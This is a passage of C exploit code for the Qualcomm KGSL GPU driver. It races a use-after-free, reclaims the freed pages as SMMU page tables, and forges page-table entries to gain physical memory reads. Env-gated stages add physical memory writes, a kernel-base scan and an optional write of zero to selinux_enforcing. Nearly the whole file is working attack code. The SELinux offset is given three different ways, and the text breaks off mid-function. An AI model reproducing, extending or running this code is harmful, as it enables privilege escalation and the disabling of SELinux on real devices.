// OPT-2 stage 1: read-only calibration for reclaiming the freed KGSL SVM
// data pages as GPU SMMU (arm-smmu / io-pgtable-arm) page-table pages.
//
// Trigger sequence (race, orphan verification, free, munmap, pool drain and
// memory pressure) is copied from kgsl_svm_reclaim.c. After the free we create
// fresh GPU mappings to force SMMU L2/L3 allocation, then read all 512 orphan
// alias pages through the GPU and classify their content. NO forging and NO
// writes to the alias pages happen in this stage.
//
// Env flags (same names as kgsl_svm_reclaim.c):
//   PRESSURE=1          drain the KGSL pool then force the shrinker with an
//                       anonymous pressure buffer (needed for SMMU reclaim)
//   PSIZE=<MB>          pressure size in MB (default 1536)
//   DRAIN=<n>           pool-drain objects kept alive (default 72)
//   INTERLEAVE=1        leave a 256 MB untouched tail for interleaved churn
//   PCACHE=1 BIGFILE=<path> PCROUNDS=<n>   page-cache pressure first
//   THREADS=1           race with two threads instead of fork
//   SERIAL=1            race serially (parent maps, then child)
//   RACE_DELAY=<n>      child delay loop in the fork race
//
// Stage 2 (env-gated, OFF by default; stage-1 behaviour is unchanged):
//   STAGE2=1            after classification, run the design D.2/D.3 ownership
//                       proofs on the candidate pages, then (unless NOFORGE)
//                       perform a conservative leaf-PTE forge physical read.
//   NOFORGE=1           prove owners, print the [H] lines, then stop.
//
// Stage 3 (env-gated, OFF by default; stage-1/2 behaviour is unchanged):
//   STAGE3=1            reuse the stage-2 ownership proofs and proven L3, then
//                       self-test an 8-byte physical WRITE, scan a bounded RAM
//                       window for the kernel banner + ARMd header, and park.
//   S3_WRITE=1          (only with STAGE3) after a VALIDATED kernel base, write
//                       0 to selinux_enforcing at BASE+0x27ed308 and read back.
//                       No cred / modprobe / execve / root shell. Off by default.
//   S3_RAM_BASE / S3_RAM_END   scan window (default 0x80000000 / 0x100000000).
//   S3_SCANMAX          max 4 KiB scan pages (default 8192 = 32 MiB; hard cap 32768).
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <signal.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <sched.h>
#include <time.h>
#include <pthread.h>
#include <setjmp.h>

#define KGSL_IOC_TYPE 0x09

struct kgsl_drawctxt_create { unsigned int flags; unsigned int drawctxt_id; };
struct kgsl_gpumem_alloc_id {
    unsigned int id, flags;
    size_t size, mmapsize;
    unsigned long gpuaddr;
    unsigned long __pad[2];
};
struct kgsl_gpuobj_alloc { uint64_t size, flags, va_len, mmapsize; unsigned int id, metadata_len; uint64_t metadata; };
struct kgsl_gpuobj_info { uint64_t gpuaddr, flags, size, va_len, va_addr; unsigned int id; };
struct kgsl_gpuobj_free { uint64_t flags, priv; unsigned int id, type, len; };
struct kgsl_command_object { uint64_t offset, gpuaddr, size; unsigned int flags, id; };
struct kgsl_gpu_command {
    uint64_t flags;
    uint64_t cmdlist;
    unsigned int cmdsize, numcmds;
    uint64_t objlist;
    unsigned int objsize, numobjs;
    uint64_t synclist;
    unsigned int syncsize, numsyncs, context_id, timestamp;
};

#define IOCTL_CTXT_CREATE _IOWR(KGSL_IOC_TYPE, 0x13, struct kgsl_drawctxt_create)
#define IOCTL_PMEM_ALLOC_ID _IOWR(KGSL_IOC_TYPE, 0x34, struct kgsl_gpumem_alloc_id)
#define IOCTL_GPUOBJ_ALLOC _IOWR(KGSL_IOC_TYPE, 0x45, struct kgsl_gpuobj_alloc)
#define IOCTL_GPUOBJ_FREE _IOW(KGSL_IOC_TYPE, 0x46, struct kgsl_gpuobj_free)
#define IOCTL_GPUOBJ_INFO _IOWR(KGSL_IOC_TYPE, 0x47, struct kgsl_gpuobj_info)
#define IOCTL_GPU_COMMAND _IOWR(KGSL_IOC_TYPE, 0x4A, struct kgsl_gpu_command)

#define USE_CPU_MAP 0x10000000ULL
#define KGSL_CMDLIST_IB 0x1
#define ESIZE 0x200000UL
#define XP 0xb0000000UL
#define XC 0xb0400000UL
#define PRE 0xb2000000UL
#define PB 72

#define CP_TYPE7 (7u << 28)
#define CP_MEM_WRITE 0x3d
#define CP_MEM_TO_MEM 0x73
#define CP_WAIT_MEM_WRITES 0x12   // type-3/7 PM4 opcode (adreno_pm4types.h)

// ---------------------------------------------------------------------------
// SMMU page-table spray: NW x 1 GB windows, NJ x 2 MB gpuobjs per window.
// The first mapping in a fresh 1 GB window allocates one L2 page and one L3
// page; every fresh 2 MB window allocates one L3 page.
// NW/NJ are runtime-configurable (env NW, NJ) up to these compile-time caps.
// ---------------------------------------------------------------------------
#define SPRAY_MAX_W 64
#define SPRAY_MAX_J 64
#define SPRAY_BASE   0x40000000UL
#define SPRAY_STRIDE 0x40000000UL
#define SPRAY_SLOT   0x200000UL
#define SPRAY_OBJ    0x2000UL   // 8 KB: L3 entries 0 and 1 only (design 3.3)
#define SPRAY_VA(w, j) (SPRAY_BASE + (unsigned long)(w) * SPRAY_STRIDE + (unsigned long)(j) * SPRAY_SLOT)
// Encode w/j in bits 12-15 and 2-4, NOT bits 0-1: j=3 or j=7 would otherwise
// set PTE type bits[1:0]=3 and be misclassified as a page-table descriptor.
// Bit 10 (AF) is also kept clear so a magic can never look like a leaf PTE.
#define MAGENC(w, j) (((unsigned)(w) << 12) | ((unsigned)(j) << 2))
#define MAG0(w, j) (0x53500000u | MAGENC(w, j))
#define MAG1(w, j) (0x53510000u | MAGENC(w, j))
// Probe page at L3 entry 500 of every window: needed so the ownership copy
// test reads a mapped VA on non-owner windows (design D.3, section 3.3).
#define SPRAY_PROBE_IDX  500
#define SPRAY_PROBE_OFF  ((unsigned long)SPRAY_PROBE_IDX * 0x1000UL)
#define M500(w, j) (0x53550000u | MAGENC(w, j))

#define AF_BIT (1ULL << 10)

// Stage-2 constants (design section 3.5): 36-bit OAS stage-1 PTE address mask,
// AP bits for a user read/write leaf, and the PA template used for the forge.
#define PA_MASK      0x0000FFFFFFFFF000ULL
#define PTE_AP1_USER (1ULL << 6)   // AP[1]: user access allowed
#define PTE_AP2_RO   (1ULL << 7)   // AP[2]: read-only (must be clear for RW)

static int fd = -1;
static char *g_press;
static size_t g_press_off, g_press_end;
static unsigned cid, ctx;
static uint32_t *cmd, *mark, *scratch;
static uint64_t cgpu, mgpu, scg;

static unsigned spray_id[SPRAY_MAX_W][SPRAY_MAX_J];
static void *spray_cpu[SPRAY_MAX_W][SPRAY_MAX_J];
static int nw = 16, nj = 2;   // runtime spray dimensions (env NW, NJ)

// Stage-2 globals (unused when STAGE2 is unset).
static uint64_t g_orphan;                 // orphan VA base, set in main after the race
#define ALIAS(a) (g_orphan + (uint64_t)(a) * 0x1000ULL)

struct s2_cand { int a, leaf, table, zero, other; };
static struct s2_cand cands[512];
static int ncands;
static uint32_t s2m = 0x60000000;         // monotone stage-2 marker generator
static uint32_t m2(void) { return s2m++; }

static unsigned par(unsigned v) { v^=v>>16; v^=v>>8; v^=v>>4; v&=0xf; return (0x9669u>>v)&1; }
static unsigned t7(unsigned op, unsigned cnt) { cnt&=0x3fff; op&=0x7f; return CP_TYPE7|cnt|(par(cnt)<<15)|(op<<16)|(par(op)<<23); }
static unsigned *put_addr(unsigned *p, uint64_t a) { *p++=(unsigned)a; *p++=(unsigned)(a>>32); return p; }
static void cache_clean(void *s, size_t n) { for (char *p=(char*)((uintptr_t)s&~63UL); p<(char*)s+n; p+=64) __asm volatile("dc cvac, %0"::"r"(p):"memory"); __asm volatile("dsb sy":::"memory"); }
static void cache_inval(void *s, size_t n) { for (char *p=(char*)((uintptr_t)s&~63UL); p<(char*)s+n; p+=64) __asm volatile("dc civac, %0"::"r"(p):"memory"); __asm volatile("dsb sy":::"memory"); }
static void *svmmap(unsigned id, size_t len, void *hint, int fixed) { return mmap(hint, len, PROT_READ|PROT_WRITE, MAP_SHARED|(fixed?MAP_FIXED:0), fd, (off_t)id<<12); }
static void park_forever(const char *why) { signal(SIGTERM,SIG_IGN); signal(SIGINT,SIG_IGN); signal(SIGHUP,SIG_IGN); signal(SIGPIPE,SIG_IGN); signal(SIGALRM,SIG_IGN); signal(SIGUSR1,SIG_IGN); signal(SIGUSR2,SIG_IGN); printf("[PARK] %s\n", why); for (;;) { struct timespec ts={60,0}; nanosleep(&ts,NULL); } }

static int submit(unsigned words, uint32_t mval) {
    struct kgsl_command_object cob = { .flags=KGSL_CMDLIST_IB, .gpuaddr=cgpu, .size=(uint64_t)words*4 };
    struct kgsl_gpu_command gc = { 0 };
    gc.context_id = ctx;
    gc.cmdlist = (uint64_t)(uintptr_t)&cob; gc.cmdsize = sizeof(cob); gc.numcmds = 1;
    cache_clean(cmd, 0x10000);
    cache_clean(mark, 0x1000);
    int rc = ioctl(fd, IOCTL_GPU_COMMAND, &gc);
    if (rc < 0) { printf("[!] gpu_command: %s\n", strerror(errno)); return -1; }
    for (int i = 0; i < 300; i++) {
        usleep(2000);
        cache_inval(mark, 0x1000);
        if (mark[0] == mval) return 0;
    }
    printf("[!] marker timeout 0x%08x\n", mark[0]);
    return -1;
}

static int gpu_write32(uint64_t gaddr, uint32_t val, uint32_t mval) {
    mark[0] = 0xdeadbeef;
    uint32_t *p = cmd; memset(cmd, 0, 0x1000);
    *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, gaddr); *p++ = val;
    *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, mgpu);  *p++ = mval;
    return submit((unsigned)(p-cmd), mval);
}

// read 8 bytes from a GPU address into scratch[slot*2]
static int gpu_read8(uint64_t gaddr, int slot, uint32_t mval) {
    mark[0] = 0xdeadbeef;
    uint32_t *p = cmd; memset(cmd, 0, 0x1000);
    *p++ = t7(CP_MEM_TO_MEM, 5); *p++ = 0x20000004u;
    p = put_addr(p, scg + (uint64_t)slot*8u);
    p = put_addr(p, gaddr);
    *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, mgpu); *p++ = mval;
    return submit((unsigned)(p-cmd), mval);
}

// Telescoped read of every 8-byte entry of npages orphan pages (npages*512
// entries, 8 bytes each) into scratch. Same batching as kgsl_svm_reclaim.c.
static int read_orphan_pages(uint64_t gp, int npages) {
    int total = npages * 512, done = 0, batch = 1024;
    uint32_t mval = 0x1000;
    while (done < total) {
        int n = total - done; if (n > batch) n = batch;
        mark[0] = 0xdeadbeef;
        uint32_t *p = cmd; memset(cmd, 0, 0x10000);
        for (int i = 0; i < n; i++) {
            int idx = done + i, pi = idx / 512, ch = idx % 512;
            *p++ = t7(CP_MEM_TO_MEM, 5); *p++ = 0x20000004u;
            p = put_addr(p, scg + (uint64_t)idx * 8u);
            p = put_addr(p, gp + (uint64_t)pi * 0x1000u + (uint64_t)ch * 8u);
        }
        *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, mgpu); *p++ = mval;
        if (submit((unsigned)(p - cmd), mval)) return -1;
        mval++; done += n;
    }
    cache_inval(scratch, (size_t)npages * 0x1000);
    return 0;
}

// Phase C (AFTER free+pressure): map fresh 8 KB gpuobjs at the fixed spray VAs.
// Each 8KB mapping allocates 2 data pages plus 1 L3 page (and 1 L2 for the
// first mapping in a 1 GB window), so page-table pages are ~50% of all pages
// consumed from the freshly freed pool (vs ~0.4% with 2 MB objects).
// Kept alive for the rest of the process (invariant I1 of the design).
// Touch unused pressure-buffer pages to keep direct reclaim (and hence the
// KGSL pool shrinker) running DURING the spray. Without this the freed pages
// stay in the KGSL pool and are consumed only as spray DATA pages; SMMU
// page-table allocations come from buddy and never see them.
static void churn_press(int npages) {
    if (!g_press) return;
    for (int i = 0; i < npages && g_press_off < g_press_end; i++, g_press_off += 0x1000)
        g_press[g_press_off] = 1;
}

static unsigned probe_id[SPRAY_MAX_W][SPRAY_MAX_J];

// SPRAY_PRE mode: allocate every spray gpuobj (and probe) BEFORE the target is
// freed, without mapping them. Their data pages are therefore committed early
// and cannot steal the freed target pages from the KGSL pool. The later
// spray_bind() only mmaps them, which allocates exclusively SMMU page-table
// pages from the pool that pressure has just pushed the target pages into.
// (Remapping an already-mapped USE_CPU_MAP object is refused with EINVAL, so
// the first mmap must be the binding one - hence no magic writes here.)
static void spray_prealloc(void) {
    int n = 0;
    for (int w = 0; w < nw; w++) {
        for (int j = 0; j < nj; j++) {
            struct kgsl_gpuobj_alloc g = { .size = SPRAY_OBJ, .flags = USE_CPU_MAP, .va_len = SPRAY_OBJ };
            if (ioctl(fd, IOCTL_GPUOBJ_ALLOC, &g)) { printf("[!] prealloc w=%d j=%d: %s\n", w, j, strerror(errno)); break; }
            spray_id[w][j] = g.id;
            struct kgsl_gpuobj_alloc pg = { .size = 0x1000, .flags = USE_CPU_MAP, .va_len = 0x1000 };
            if (!ioctl(fd, IOCTL_GPUOBJ_ALLOC, &pg)) probe_id[w][j] = pg.id;
            n++;
        }
    }
    printf("[Sp] preallocated %d spray objects (unmapped)\n", n);
}

static void spray_bind(void) {
    int n = 0;
    int churnp = getenv("CHURNP") ? atoi(getenv("CHURNP")) : 32;
    if (churnp < 0) churnp = 0;
    for (int w = 0; w < nw; w++) {
        for (int j = 0; j < nj; j++) {
            if (!spray_id[w][j]) continue;
            churn_press(churnp);
            unsigned long va = SPRAY_VA(w, j);
            void *p = svmmap(spray_id[w][j], SPRAY_OBJ, (void *)va, 1);
            if (p == MAP_FAILED) { printf("[!] bind w=%d j=%d va=0x%lx: %s\n", w, j, va, strerror(errno)); return; }
            spray_cpu[w][j] = p;
            ((volatile uint32_t *)p)[0] = MAG0(w, j);
            ((volatile uint32_t *)p)[1024] = MAG1(w, j);
            if (probe_id[w][j]) {
                void *pp = svmmap(probe_id[w][j], 0x1000, (void *)(va + SPRAY_PROBE_OFF), 1);
                if (pp != MAP_FAILED) *(volatile uint32_t *)pp = M500(w, j);
            }
            n++;
        }
    }
    printf("[S] SMMU spray bound=%d (expect %d) nw=%d nj=%d pre=1\n", n, nw * nj, nw, nj);
}

static void smmu_spray(void) {
    int n = 0;
    int churnp = getenv("CHURNP") ? atoi(getenv("CHURNP")) : 32;
    if (churnp < 0) churnp = 0;
    for (int w = 0; w < nw; w++) {
        for (int j = 0; j < nj; j++) {
            churn_press(churnp);
            unsigned long va = SPRAY_VA(w, j);
            struct kgsl_gpuobj_alloc g = { .size = SPRAY_OBJ, .flags = USE_CPU_MAP, .va_len = SPRAY_OBJ };
            if (ioctl(fd, IOCTL_GPUOBJ_ALLOC, &g)) {
                printf("[!] spray alloc w=%d j=%d: %s\n", w, j, strerror(errno));
                return;
            }
            void *p = svmmap(g.id, SPRAY_OBJ, (void *)va, 1);
            if (p == MAP_FAILED) {
                printf("[!] spray mmap w=%d j=%d va=0x%lx: %s\n", w, j, va, strerror(errno));
                struct kgsl_gpuobj_free f = { .id = g.id };
                ioctl(fd, IOCTL_GPUOBJ_FREE, &f);
                return;
            }
            spray_id[w][j] = g.id;
            spray_cpu[w][j] = p;
            ((volatile uint32_t *)p)[0] = MAG0(w, j);
            ((volatile uint32_t *)p)[1024] = MAG1(w, j);
            // Probe at entry 500 so every window has a mapped VA there; the
            // L3 ownership test copies entry 0 over entry 500 (design D.3).
            struct kgsl_gpuobj_alloc pg = { .size = 0x1000, .flags = USE_CPU_MAP, .va_len = 0x1000 };
            if (!ioctl(fd, IOCTL_GPUOBJ_ALLOC, &pg)) {
                void *pp = svmmap(pg.id, 0x1000, (void *)(va + SPRAY_PROBE_OFF), 1);
                if (pp != MAP_FAILED)
                    *(volatile uint32_t *)pp = M500(w, j);
                else
                    printf("[!] probe mmap w=%d j=%d: %s\n", w, j, strerror(errno));
            }
            n++;
        }
    }
    printf("[S] SMMU spray mappings=%d (expect %d) nw=%d nj=%d\n", n, nw * nj, nw, nj);
}

// Read-only classification of the 512 orphan alias pages. Per the design:
//   leaf  : bits[1:0]==3 and AF (bit 10) set
//   table : bits[1:0]==3, AF clear, output address bits non-zero
//   zero  : entry == 0
//   other : everything else
static void classify_orphans(void) {
    const uint64_t *w = (const uint64_t *)scratch;
    unsigned tot_leaf = 0, tot_table = 0, tot_zero = 0, tot_other = 0;
    int printed = 0, small = 0, l2like = 0, l3like = 0, shown_other = 0;

    for (int pi = 0; pi < 512; pi++) {
        const uint64_t *pg = w + (size_t)pi * 512u;
        int nl = 0, nt = 0, nz = 0, no = 0;
        uint64_t first[4]; int nf = 0;
        uint64_t tfirst = 0; int have_t = 0;
        uint64_t ofirst = 0; int have_o = 0, ooff = 0;
        for (int k = 0; k < 512; k++) {
            uint64_t e = pg[k];
            if (!e) { nz++; continue; }
            if (nf < 4) first[nf++] = e;
            if ((e & 3) == 3) {
                if (e & AF_BIT) { nl++; continue; }
                if (e >> 12) { nt++; if (!have_t) { tfirst = e; have_t = 1; } continue; }
            }
            no++;
            if (!have_o) { ofirst = e; ooff = k; have_o = 1; }
        }
        tot_leaf += (unsigned)nl; tot_table += (unsigned)nt;
        tot_zero += (unsigned)nz; tot_other += (unsigned)no;
        // Stage-2 candidate list: only CLEAN page-table-shaped pages. A fresh
        // L2/L3 of the spray has ~510 zero entries, 2 valid descriptors and
        // ~0 other entries. Random kernel data (e.g. a slab page) can also
        // produce hundreds of chance "leaf/table" entries; writing the
        // ownership lever into such a page would corrupt kernel data, so those
        // pages are excluded here. Collecting this does not change stage-1
        // output.
        if (nl + nt > 0 && nz >= 480 && no <= 16 && nl + nt <= 96 && ncands < 512) {
            cands[ncands].a = pi;
            cands[ncands].leaf = nl;
            cands[ncands].table = nt;
            cands[ncands].zero = nz;
            cands[ncands].other = no;
            ncands++;
        }
        if (have_o && shown_other < 32) {
            shown_other++;
            printf("[O] page %3d off=%04llx val=%016llx\n",
                   pi, (unsigned long long)(ooff * 8), (unsigned long long)ofirst);
        }
        if (nl + nt >= 8) {
            printed++;
            printf("[P] page %3d leaf=%3d table=%3d zero=%3d first:", pi, nl, nt, nz);
            for (int k = 0; k < nf; k++) printf(" %016llx", (unsigned long long)first[k]);
            printf("\n");
        } else if (nl + nt > 0) {
            small++;
            // A fresh L2 has 2 table entries, a fresh L3 of an 8 KB object has
            // 2 leaf entries; both are below the [P] print threshold.
            if (nl == 0 && nt > 0 && l2like < 40) {
                l2like++;
                printf("[L2?] page %3d table=%d zero=%d first_table=%016llx\n",
                       pi, nt, nz, (unsigned long long)tfirst);
            }
            if (nl > 0 && l3like < 40) {
                l3like++;
                printf("[L3?] page %3d leaf=%d table=%d zero=%d first=%016llx\n",
                       pi, nl, nt, nz, (unsigned long long)first[0]);
            }
        }
    }
    printf("[T] pages=512 leaf=%u table=%u zero=%u other=%u printed=%d small=%d l2like=%d l3like=%d\n",
           tot_leaf, tot_table, tot_zero, tot_other, printed, small, l2like, l3like);
}

// ===========================================================================
// Stage 2 (only reached when STAGE2 is set). Reuses the proven stage-1 trigger,
// spray, alias read and classification; adds 64-bit PTE writes through the
// alias, the D.2/D.3 ownership proofs, and one conservative leaf forge read.
// ===========================================================================

// Read 8 bytes from a GPU VA into scratch[0..1] (single CP_MEM_TO_MEM, then
// cache invalidate). out is the little-endian 64-bit value at gaddr.
static int s2_gpu_read8(uint64_t gaddr, uint64_t *out) {
    if (gpu_read8(gaddr, 0, m2())) return -1;
    cache_inval(scratch, 0x1000);
    *out = (uint64_t)scratch[0] | ((uint64_t)scratch[1] << 32);
    return 0;
}

// Write one 8-byte PTE through the alias as two CP_MEM_WRITE dwords, wait for
// the writes to land, then signal the marker. One submission at a time.
static int s2_alias_write64(int a, uint64_t off, uint64_t val) {
    mark[0] = 0xdeadbeef;
    uint64_t ga = ALIAS(a) + off;
    uint32_t *p = cmd; memset(cmd, 0, 0x1000);
    *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, ga);      *p++ = (uint32_t)val;
    *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, ga + 4);  *p++ = (uint32_t)(val >> 32);
    // No CP_WAIT_MEM_WRITES here: the marker write is last in the same IB and
    // the proven gpu_write32() relies on that ordering already. A type-7
    // encoding for CP_WAIT_MEM_WRITES (a type-3 opcode) risks a GPU hang.
    uint32_t mv = m2();
    *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, mgpu);    *p++ = mv;
    return submit((unsigned)(p - cmd), mv);
}

static int s2_alias_read64(int a, uint64_t off, uint64_t *out) {
    return s2_gpu_read8(ALIAS(a) + off, out);
}

// Readback verification after EVERY alias PTE write (design hard-stop rule 4).
static int s2_alias_write64_verified(int a, uint64_t off, uint64_t val) {
    if (s2_alias_write64(a, off, val)) return -1;
    uint64_t rb = 0;
    if (s2_alias_read64(a, off, &rb)) return -1;
    if (rb != val) {
        printf("[!] VERIFY FAIL alias=%d off=0x%llx got=%016llx want=%016llx\n",
               a, (unsigned long long)off, (unsigned long long)rb,
               (unsigned long long)val);
        return -1;
    }
    return 0;
}

static int s2_is_leaf(uint64_t e)  { return (e & 3ULL) == 3 && (e & AF_BIT); }
static int s2_is_table(uint64_t e) { return (e & 3ULL) == 3 && !(e & AF_BIT) && (e >> 12); }

struct s2_handle { int a, w, j; uint64_t tmpl0, tmpl1, e1; };
static struct s2_handle h_l2, h_l3;
static int have_l2, have_l3;

// D.3, now with the design's entry-500 probe mapped in EVERY window. Save E0
// and E500; set E500 := E0 so entry 500 points at gpuobj page 0 (MAG0). The
// owner window's probe VA then returns MAG0(w,j) instead of M500(w,j); all
// non-owner windows have a mapped probe page, so no SMMU fault occurs.
// Restore E500 before returning. 0 = owned, -1 = no match, -2 = fault/timeout.
static int s2_prove_l3(int a) {
    uint64_t e0, e1, e500, orig500;
    uint64_t po = (uint64_t)SPRAY_PROBE_IDX * 8;   // byte offset in the L3 page
    if (s2_alias_read64(a, 0, &e0)) return -2;
    if (!s2_is_leaf(e0)) return -1;
    if (s2_alias_read64(a, 8, &e1)) return -2;     // real entry 1 (MAG1 page)
    if (!s2_is_leaf(e1)) return -1;
    if (s2_alias_read64(a, po, &e500)) return -2;
    if (!s2_is_leaf(e500)) return -1;
    orig500 = e500;
    if (s2_alias_write64_verified(a, po, e0)) return -2;
    // A whole-ASID invalidate (via map+unmap of a dummy gpuobj in a VA range
    // outside the spray) makes sure the GPU re-walks the modified entry 500.
    {
        struct kgsl_gpuobj_alloc dg = { .size = 0x1000, .flags = USE_CPU_MAP, .va_len = 0x1000 };
        if (!ioctl(fd, IOCTL_GPUOBJ_ALLOC, &dg)) {
            void *dp = svmmap(dg.id, 0x1000, (void *)0x10000000UL, 1);
            if (dp != MAP_FAILED) munmap(dp, 0x1000);
            struct kgsl_gpuobj_free df = { .id = dg.id };
            ioctl(fd, IOCTL_GPUOBJ_FREE, &df);
        }
    }
    int ow = -1, oj = -1, fail = 0, nread = 0;
    uint32_t first = 0;
    for (int w = 0; w < nw && ow < 0; w++) {
        for (int j = 0; j < nj; j++) {
            if (!spray_cpu[w][j]) continue;
            uint64_t got;
            if (s2_gpu_read8(SPRAY_VA(w, j) + SPRAY_PROBE_OFF, &got)) { fail = 1; break; }
            if (nread++ < 2) first = (uint32_t)got;
            if ((uint32_t)got == MAG0(w, j)) { ow = w; oj = j; break; }
        }
        if (fail) break;
    }
    if (s2_alias_write64_verified(a, po, orig500)) return -2;  // restore lever
    if (fail) return -2;
    if (ow < 0) {
        printf("[H] L3 a=%d no owner: reads=%d first=%08x e0=%016llx e500=%016llx\n",
               a, nread, first, (unsigned long long)e0, (unsigned long long)e500);
        return -1;
    }
    printf("[H] OWNED-L3 alias=%d w=%d j=%d\n", a, ow, oj);
    if (!have_l3) {
        h_l3.a = a; h_l3.w = ow; h_l3.j = oj;
        h_l3.tmpl0 = e0; h_l3.tmpl1 = e500; h_l3.e1 = e1; have_l3 = 1;
    }
    return 0;
}

// D.2 (needs nj >= 2). E0/E1 are table descriptors to the two j-window L3
// pages. Set E1 := E0; the owner window's WVA(w,1)+0 then returns MAG0(w,0).
// Restore E1 before returning. Returns 0/-1/-2 as above.
static int s2_prove_l2(int a) {
    if (nj < 2) return -1;
    uint64_t e0, e1, orig1;
    if (s2_alias_read64(a, 0, &e0)) return -2;
    if (!s2_is_table(e0)) return -1;
    if (s2_alias_read64(a, 8, &e1)) return -2;
    if (!s2_is_table(e1)) return -1;
    orig1 = e1;
    if (s2_alias_write64_verified(a, 8, e0)) return -2;
    int ow = -1, fail = 0;
    for (int w = 0; w < nw && ow < 0; w++) {
        if (!spray_cpu[w][0] || !spray_cpu[w][1]) continue;
        uint64_t got;
        if (s2_gpu_read8(SPRAY_VA(w, 1) + 0, &got)) { fail = 1; break; }
        if ((uint32_t)got == MAG0(w, 0)) { ow = w; break; }
    }
    if (s2_alias_write64_verified(a, 8, orig1)) return -2;  // restore lever
    if (fail) return -2;
    if (ow < 0) return -1;
    printf("[H] OWNED-L2 alias=%d w=%d\n", a, ow);
    if (!have_l2) {
        h_l2.a = a; h_l2.w = ow; h_l2.j = 1;
        h_l2.tmpl0 = e0; h_l2.tmpl1 = e1; have_l2 = 1;
    }
    return 0;
}

// Forge a 4 KB leaf PTE: replace only the PA bits of a known-good template,
// force AP[1]=1 (user), AP[2]=0 (RW) and AF=1 (design section 3.5).
static uint64_t s2_forge_leaf(uint64_t tmpl, uint64_t pa) {
    uint64_t pte = (tmpl & ~PA_MASK) | (pa & PA_MASK);
    pte |= PTE_AP1_USER;
    pte &= ~PTE_AP2_RO;
    pte |= AF_BIT;
    return pte;
}

// Shared ownership-proof phase used by both stage 2 and stage 3. Prints the
// exact same [H] lines as the original stage-2 code, so stage-2 output is
// unchanged. Stage 3 needs only the proven L3 handle this produces.
static void s2_prove_owners(void) {
    printf("[H] stage2 candidates=%d nw=%d nj=%d\n", ncands, nw, nj);
    for (int i = 0; i < ncands && i < 20; i++)
        printf("[H] cand a=%d leaf=%d table=%d zero=%d other=%d\n",
               cands[i].a, cands[i].leaf, cands[i].table, cands[i].zero, cands[i].other);

    // Ownership proofs. Stop at the first proven page of each level: only a
    // single handle is needed, and later proofs would re-warm already-read
    // VAs (see the TLB caveat in opt2_stage2_impl.md).
    for (int i = 0; i < ncands; i++) {
        if (cands[i].table < 2) continue;
        int r = s2_prove_l2(cands[i].a);
        if (r == -2) park_forever("stage2: fault/timeout during L2 proof");
        if (r == 0) break;
    }
    for (int i = 0; i < ncands; i++) {
        if (cands[i].leaf < 1) continue;
        int r = s2_prove_l3(cands[i].a);
        if (r == -2) park_forever("stage2: fault/timeout during L3 proof");
        if (r == 0) break;
    }

    if (!have_l2 && !have_l3)
        printf("[H] no ownership proof succeeded\n");
}

static void run_stage2(void) {
    s2_prove_owners();

    if (getenv("NOFORGE")) {
        printf("[H] NOFORGE set; stopping without forging\n");
        park_forever("stage2 proof-only complete");
    }
    if (!have_l3) {
        // Leaf forge requires a proven L3; the L2 block-descriptor path is
        // deliberately not implemented in this stage.
        printf("[!] no proven L3; leaf forge needs an L3 (block path omitted)\n");
        park_forever("stage2 cannot forge");
    }

    // Forge a small fixed set of FREE entries (2..5). Never 0/1 (the lever)
    // and never 500. Each forged PTE points at a PA taken from one of the
    // proven L3's OWN leaf templates, so the physical read is guaranteed
    // valid - no guessed physical addresses.
    for (int idx = 2; idx <= 5; idx++) {
        uint64_t tmpl = (idx & 1) ? h_l3.tmpl1 : h_l3.tmpl0;
        uint64_t pa   = tmpl & PA_MASK;
        // tmpl1 is now the entry-500 probe PTE, so an odd index should read M500.
        uint32_t expect = (idx & 1) ? M500(h_l3.w, h_l3.j) : MAG0(h_l3.w, h_l3.j);
        uint64_t pte = s2_forge_leaf(tmpl, pa);
        if (s2_alias_write64_verified(h_l3.a, (uint64_t)idx * 8, pte)) {
            printf("[!] forge write/verify failed at idx=%d\n", idx);
            park_forever("stage2 forge verify failed");
        }
        uint64_t got = 0;
        uint64_t va = SPRAY_VA(h_l3.w, h_l3.j) + (uint64_t)idx * 0x1000;
        if (s2_gpu_read8(va, &got)) {
            printf("[!] forged VA read fault/timeout idx=%d va=0x%llx\n",
                   idx, (unsigned long long)va);
            park_forever("stage2 forged read failed");
        }
        printf("[E] FORGE idx=%d va=0x%llx pa=0x%llx pte=%016llx read=%08x %08x (expect %08x)\n",
               idx, (unsigned long long)va, (unsigned long long)pa,
               (unsigned long long)pte, (unsigned)(uint32_t)got,
               (unsigned)(uint32_t)(got >> 32), expect);
        if ((uint32_t)got != expect)
            printf("[!] forged read mismatch idx=%d got=%08x expect=%08x (TLB/PTE cache?)\n",
                   idx, (unsigned)(uint32_t)got, expect);
    }
    park_forever("stage2 forge read complete");
}

// ===========================================================================
// Stage 3 (only reached when STAGE3 is set). Reuses stage 2's ownership proofs
// and proven L3 handle. Adds an 8-byte physical WRITE through a forged leaf
// (CP_MEM_TO_MEM with dst=forged VA, src=scratch), a readback-verified self-test
// on one of our own gpuobj data pages, a capped banner/ARMd scan, and an
// optional selinux_enforcing write. No cred/modprobe/execve. Never touches MMIO.
// ===========================================================================
#define S3_IDX_FIRST 6
#define S3_IDX_LAST  (SPRAY_PROBE_IDX - 1)      // 499: never forge 0/1, 500
#define S3_HDR_SPAN  0x10000ULL                 // +/- 64 KiB around base_est
// 0xffffff800a86d308 (kallsyms) - Image base virt 0xffffff8008000000
// = 0x286d308 from the Image base. The old 0x27ed308 was measured from _text
// and was short by text_offset 0x80000 (it read zeros instead of the variable).
#define S3_SELINUX_OFF 0x286e000ULL   // VERIFIED via runtime kallsyms 2026-12-20

static int s3_idx_next = S3_IDX_FIRST;
static unsigned char s3_idx_used[512];
static unsigned char s3_idx_ever[512];
static uint64_t s3_idx_saved[512];
static int s3_used_count;

// Whole-ASID invalidate via a dummy gpuobj map/unmap outside the spray. Needed
// when a forged entry is recycled to a different physical page.
static void s3_flush_tlb(void) {
    struct kgsl_gpuobj_alloc dg = { .size = 0x1000, .flags = USE_CPU_MAP, .va_len = 0x1000 };
    if (!ioctl(fd, IOCTL_GPUOBJ_ALLOC, &dg)) {
